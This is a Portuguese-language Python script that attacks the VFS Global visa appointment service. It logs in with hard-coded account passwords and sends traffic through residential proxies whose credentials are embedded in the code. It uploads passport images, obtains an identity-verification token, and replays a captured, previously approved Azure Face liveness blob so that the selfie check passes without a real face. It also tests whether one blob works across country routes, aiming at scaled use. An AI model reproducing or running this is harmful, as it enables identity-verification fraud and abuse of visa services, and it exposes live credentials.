#!/usr/bin/env python3
"""TESTE DE REPLAY API — modo "máquina": zero browser, blob aprovado replayed.

Fluxo:
  1. Login + OCR + URN (igual ao teste_facial_auto.py).
  2. Chama idnfytoken → JWT fresco, NUNCA usado pela Azure.
  3. Faz os 3 POSTs à Azure DIRECTO (urllib), com o blob aprovado do
     captura_blob_aprovado.json como singleModal.
  4. Chama idnfystatus → se APPROVED, ganhámos.

Uso:
  py -3.15 teste_replay_api.py passaportes/schengen/teste1 captura_blob_aprovado.json
"""
import os, sys, json, base64, time, ssl, random, string, asyncio
import urllib.request as ur, urllib.error as ue
from core import vfs, fluxo, payloads as P, fila as F

AQUI = os.path.dirname(os.path.abspath(__file__))
CATEGORIAS = {"schengen": "Schengen ", "nacional": "LONG"}

# Mesma conta + mesmo proxy que a captura (BRA/PT/PRT, kazolau06)
CONTAS = [
    ("kazolau06@kupay.site", "Adilson1#", None),
    ("kazolau07@kupay.site", "Adilson1#", None),
    ("kazolau08@kupay.site", "Adilson1#", None),
]
ISP_PROXIES = [
    "http://adilson:adilson_country-pt_city-cantanhede_session-p1220app_lifetime-59m@ultra.marsproxies.com:44443",
    "http://adilson:adilson_country-pt_city-cantanhede_session-4odzrsja_lifetime-59m@ultra.marsproxies.com:44443",
    "http://adilson:adilson_country-pt_city-cantanhede_session-k00tesdf_lifetime-59m@ultra.marsproxies.com:44443",
]


def post_azure(url, data, ct, auth, ua, timeout=60):
    """POST directo à Azure. Devolve (status, body_bytes, headers_dict, ms)."""
    req = ur.Request(url, data=data, method='POST')
    for k, v in {
        'Authorization': 'bearer ' + auth,
        'Content-Type': ct,
        'Origin': 'https://visa.vfsglobal.com',
        'Referer': 'https://visa.vfsglobal.com/',
        'User-Agent': ua,
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.9',
    }.items():
        req.add_header(k, v)
    ctx = ssl.create_default_context()
    t0 = time.time()
    try:
        with ur.urlopen(req, timeout=timeout, context=ctx) as r:
            return r.status, r.read(), dict(r.headers), (time.time()-t0)*1000
    except ue.HTTPError as e:
        body = e.read() if e.fp else b''
        return e.code, body, dict(e.headers) if e.headers else {}, (time.time()-t0)*1000
    except Exception as e:
        return 0, str(e).encode(), {}, (time.time()-t0)*1000


def facial_api_replay(login_res, cfg, prep, blob_json_path, log):
    """Substituto do _liveness_azure(): zero browser, 3 POSTs à Azure com blob
    capturado. Devolve {ok: bool, erro?: str, fatal?: bool}."""
    # 1) carregar o blob capturado
    with open(blob_json_path, 'r', encoding='utf-8') as f:
        cap = json.load(f)
    if not cap.get('p') or not cap['p'].get('sm'):
        return {"ok": False, "erro": "blob_json sem p.sm", "fatal": True}

    ss_body = base64.b64decode(cap['p']['ss']['body_b64'])
    sm_body = base64.b64decode(cap['p']['sm']['body_b64'])
    ae_body = base64.b64decode(cap['p']['ae']['body_b64'])
    ct_ss = cap['p']['ss']['content_type']
    ct_sm = cap['p']['sm']['content_type']
    ct_ae = cap['p']['ae']['content_type']
    log(f"   [replay] blob carregado: ss={len(ss_body)}B sm={len(sm_body)}B ae={len(ae_body)}B")

    # 2) obter JWT fresco via idnfytoken
    c = prep["c"]
    aurn = prep["aurn"]
    ref, tok, err = _idnfytoken(login_res, c, aurn)
    if err:
        return {"ok": False, "erro": err["erro"], "fatal": err.get("fatal", False)}
    log(f"   [replay] JWT novo obtido (ref={ref[:8]}…)")

    # 3) decidir user-agent (usar o da sessão API — IP e UA coerentes)
    sess = login_res.get("sessao")
    ua = getattr(sess, "user_agent", None) or \
         'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

    # 4) 3 POSTs à Azure
    BASE = "https://vfs-liveness-01.cognitiveservices.azure.com/face/v1.2"
    log("   [replay] → POST session/start")
    st, body, _, ms = post_azure(f"{BASE}/session/start", ss_body, ct_ss, tok, ua, timeout=15)
    log(f"   [replay] ← {st} ({ms:.0f}ms) body={body[:300]!r}")
    if st not in (200, 204):
        return {"ok": False, "erro": f"session/start deu {st}: {body[:200]!r}", "fatal": False}

    log(f"   [replay] → POST singleModal ({len(sm_body)}B) ★ BLOB")
    st, body, _, ms = post_azure(f"{BASE}/detectLivenessWithVerify/singleModal", sm_body, ct_sm, tok, ua, timeout=60)
    log(f"   [replay] ← {st} ({ms:.0f}ms) body={body[:300]!r}")
    if st not in (200, 204):
        return {"ok": False, "erro": f"singleModal deu {st}: {body[:200]!r}", "fatal": False}

    log("   [replay] → POST attempt/end")
    st, body, _, ms = post_azure(f"{BASE}/session/attempt/end", ae_body, ct_ae, tok, ua, timeout=15)
    log(f"   [replay] ← {st} ({ms:.0f}ms) body={body[:300]!r}")

    # 5) polling do idnfystatus
    log("   [replay] Azure OK — a esperar aprovação da VFS…")
    t0 = time.time()
    while time.time() - t0 < 70:
        time.sleep(2.5)
        status, _retry, full = _idnfystatus(login_res, c, aurn, ref)
        try: corpo = json.dumps(full, ensure_ascii=False)
        except Exception: corpo = str(full)
        log(f"   [replay] vfs-status: {corpo[:400]}")
        import re
        if re.search(r"APPROV|SUCCESS|VERIFIED|ACCEPT", status) and not re.search(r"NOT|FAIL|DENY|REJECT", status):
            return {"ok": True}
        if re.search(r"DENIED|DENY|REJECT|FAIL", status):
            return {"ok": False, "erro": f"VFS DENIED (blob replay rejeitado): {corpo[:200]}"}
    return {"ok": False, "erro": "timeout no idnfystatus"}


def _idnfytoken(login_res, c, aurn):
    r = vfs.api_call(login_res, "POST", "/appointment/idnfytoken", P.p_idnfy_token(login_res["loginUser"], c, aurn))
    d = r.get("data") or {}
    if isinstance(d.get("error"), dict):
        e = d["error"]; desc = str(e.get("description") or e.get("code") or "")
        return None, None, {"fatal": True, "erro": "idnfytoken erro: " + desc}
    ref = d.get("requestRefNumber") or d.get("requestrefnumber")
    tok = d.get("redirectUrl") or d.get("redirecturl")
    if not ref or not tok:
        return None, None, {"fatal": False, "erro": "idnfytoken sem ref/tok"}
    return ref, tok, None


def _idnfystatus(login_res, c, aurn, ref):
    r = vfs.api_call(login_res, "POST", "/appointment/idnfystatus", P.p_idnfy_status(login_res["loginUser"], c, aurn, ref))
    d = r.get("data") or {}
    return str(d.get("status") or "").upper(), d.get("canAllowRetry"), (d if isinstance(d, dict) else {})


async def main():
    if len(sys.argv) < 3:
        print("Uso: py -3.15 teste_replay_api.py <pasta_cliente> <captura_blob_aprovado.json>")
        return
    pasta_cli = os.path.abspath(sys.argv[1])
    blob_json = os.path.abspath(sys.argv[2])
    if not os.path.isdir(pasta_cli):
        print("❌ pasta inválida:", pasta_cli); return
    if not os.path.isfile(blob_json):
        print("❌ JSON inválido:", blob_json); return

    base = json.load(open(os.path.join(AQUI, "config.json"), encoding="utf-8"))
    # TESTE: usar MOZ/PT/PRT — teste CROSS-ROTA (blob capturado em bra/prt)
    # Se funcionar aqui, 1 blob aprovado serve TODAS as rotas → jackpot máximo.
    base["countrycode"] = "moz"
    base["route"]       = "moz/en/prt"
    base["missioncode"] = "prt"
    base["centerCode"]  = "POMP"   # Maputo
    base.setdefault("captcha", {})["cfURL"] = "https://visa.vfsglobal.com/moz/en/prt/login"
    base.setdefault("facial", {})["debug"] = True

    pasta_cat = os.path.basename(os.path.dirname(pasta_cli))
    categoria = "Schengen "   # BRA usa Schengen com espaço
    ficheiros = [f for f in os.listdir(pasta_cli) if os.path.isfile(os.path.join(pasta_cli, f))]
    pp = F._achar_passaporte(ficheiros)
    faces = F._achar_faces(ficheiros, pp)
    if not pp or not faces:
        print("❌ falta passaporte ou cara na pasta"); return
    job = F.Job(id=f"replay_test", categoria=categoria,
                pasta_categoria=pasta_cat, pasta=pasta_cli,
                passaporte=os.path.join(pasta_cli, pp),
                faces=[os.path.join(pasta_cli, x) for x in faces])

    print(f"Rota: {base['route']} · categoria: {categoria}")
    print(f"Blob JSON: {blob_json}")
    print(f"Cara: {faces[0]}  Passaporte: {pp}\n")

    for i, (email, pw, mailpw) in enumerate(CONTAS):
        for j, proxy in enumerate(ISP_PROXIES):
            cfg = dict(base)
            cfg["email"] = email; cfg["password"] = pw; cfg["proxy"] = proxy
            if mailpw: cfg["mailPassword"] = mailpw
            print(f"[{i+1}.{j+1}] {email} @ {proxy.split('@')[1].split(':')[0]}")
            try:
                login_res = await asyncio.to_thread(vfs.login, cfg, print, True)
            except Exception as e:
                print(f"   ⚠ login excepção: {e}"); continue
            if not login_res.get("ok"):
                print(f"   ⚠ login falhou: {login_res.get('erro')}")
                continue
            print(f"   ✅ LOGIN OK")

            print("   📄 application -> upload/OCR -> applicants…")
            prep = await asyncio.to_thread(fluxo.preparar, login_res, cfg, job, print)
            if not prep.get("ok"):
                print(f"   ❌ preparar falhou: {prep.get('classe')} - {prep.get('erro')}")
                return
            print(f"   ✅ URN {prep['urn']} · aurn {prep['aurn']}\n")

            print("   🙂 FACIAL (modo API REPLAY — zero browser)")
            r = facial_api_replay(login_res, cfg, prep, blob_json, print)
            if r.get("ok"):
                print("\n🎉 FACIAL APROVADO VIA REPLAY API — 300 AGENTES POSSÍVEIS!")
            else:
                print(f"\n❌ replay falhou: {r.get('erro')}")
            return

    print("❌ nenhuma combinação conta+ip conseguiu login")


if __name__ == "__main__":
    asyncio.run(main())
